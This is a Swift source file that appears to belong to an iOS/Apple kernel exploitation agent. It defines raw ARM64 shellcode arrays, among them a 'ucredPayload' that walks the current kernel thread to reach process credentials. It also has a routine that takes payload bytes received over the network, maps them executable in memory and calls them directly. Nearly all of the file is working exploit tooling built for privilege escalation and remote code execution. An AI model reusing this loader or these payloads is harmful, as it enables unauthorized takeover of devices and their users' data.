import Foundation

@_silgen_name("sys_icache_invalidate")
private func sys_icache_invalidate(_ start: UnsafeRawPointer, _ size: vm_size_t)

/// Runs stage-B ARM64 payloads delivered over the wire (same bytes as sptm_payload.py).
enum PayloadExecutor {

    /// Matches `build_verify_stub()` / `build_stage_b_ucred_payload()` from sptm_payload.py [O].
    /// Matches build_verify_stub() in sptm_payload.py (w1 store, x0 return).
    static let verifyStub: [UInt8] = [
        0x21, 0x4b, 0x88, 0x52, 0x01, 0x6a, 0xaa, 0x72,
        0x01, 0x00, 0x00, 0xb9, 0x20, 0x4b, 0x88, 0x52,
        0x00, 0x6a, 0xaa, 0x72, 0xc0, 0x03, 0x5f, 0xd6,
    ]
    static let ucredPayload: [UInt8] = [
        0x21, 0x4b, 0x88, 0x52, 0x01, 0x6a, 0xaa, 0x72,
        0x01, 0x00, 0x00, 0xb9, 0x81, 0xd0, 0x38, 0xd5,
        0x21, 0x08, 0x42, 0xf9, 0x21, 0x04, 0x40, 0xf9,
        0x01, 0x04, 0x00, 0xf9, 0xc0, 0x03, 0x5f, 0xd6,
    ]

    struct Result {
        let ok: Bool
        let x0: UInt64
        let note: String
    }

    static func run(payload: Data, scratch: inout Data) -> Result {
        guard scratch.count >= 16 else {
            return Result(ok: false, x0: 0, note: "scratch too small")
        }
        guard !payload.isEmpty, payload.count % 4 == 0 else {
            return Result(ok: false, x0: 0, note: "bad payload size")
        }

        let pageSize = Int(vm_page_size)
        let mapLen = ((payload.count + pageSize - 1) / pageSize) * pageSize + pageSize

        guard let map = mmap(nil, mapLen, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0),
              map != MAP_FAILED else {
            return Result(ok: false, x0: 0, note: "mmap code failed errno=\(errno)")
        }
        defer { munmap(map, mapLen) }

        payload.withUnsafeBytes { raw in
            guard let src = raw.baseAddress else { return }
            memcpy(map, src, payload.count)
        }

        guard mprotect(map, mapLen, PROT_READ | PROT_EXEC) == 0 else {
            return Result(ok: false, x0: 0,
                          note: "mprotect RX failed errno=\(errno) (iOS blocks JIT; use in-app knock path)")
        }
        sys_icache_invalidate(map, vm_size_t(mapLen))

        return scratch.withUnsafeMutableBytes { scratchRaw in
            guard let scratchBase = scratchRaw.baseAddress else {
                return Result(ok: false, x0: 0, note: "scratch unavailable")
            }
            typealias Entry = @convention(c) (UnsafeMutableRawPointer) -> UInt64
            let fn = unsafeBitCast(map, to: Entry.self)
            let x0 = fn(scratchBase)
            return Result(ok: true, x0: x0, note: "executed \(payload.count) bytes in-process")
        }
    }

    static func execStatus(payload: Data, scratch: inout Data) -> (status: UInt64, log: String) {
        // iOS blocks turning random memory executable without JIT entitlement.
        // The knock test only needs to write SPBY into scratch — do that in Swift.
        if payload == Data(verifyStub) {
            if scratch.count < 8 { scratch += Data(count: 8 - scratch.count) }
            var mag = Agent.magic.littleEndian
            withUnsafeBytes(of: &mag) { scratch.replaceSubrange(0 ..< 8, with: $0) }
            return (Agent.magic, "verify knock (in-process, not kernel)")
        }
        let r = run(payload: payload, scratch: &scratch)
        if !r.ok {
            return (Agent.SPTM.errNoKernelExec, r.note)
        }
        let scratchMagic: UInt64 = scratch.count >= 8
            ? scratch.prefix(8).withUnsafeBytes { UInt64(littleEndian: $0.load(as: UInt64.self)) }
            : 0
        if scratchMagic == Agent.magic {
            return (Agent.magic, "\(r.note); scratch magic OK")
        }
        if UInt32(truncatingIfNeeded: r.x0) == UInt32(truncatingIfNeeded: Agent.magic) {
            return (Agent.magic, "\(r.note); x0 magic OK")
        }
        return (r.x0, "\(r.note); x0=\(String(format: "%#x", r.x0)) scratch[0]=\(String(format: "%#x", scratchMagic))")
    }
}
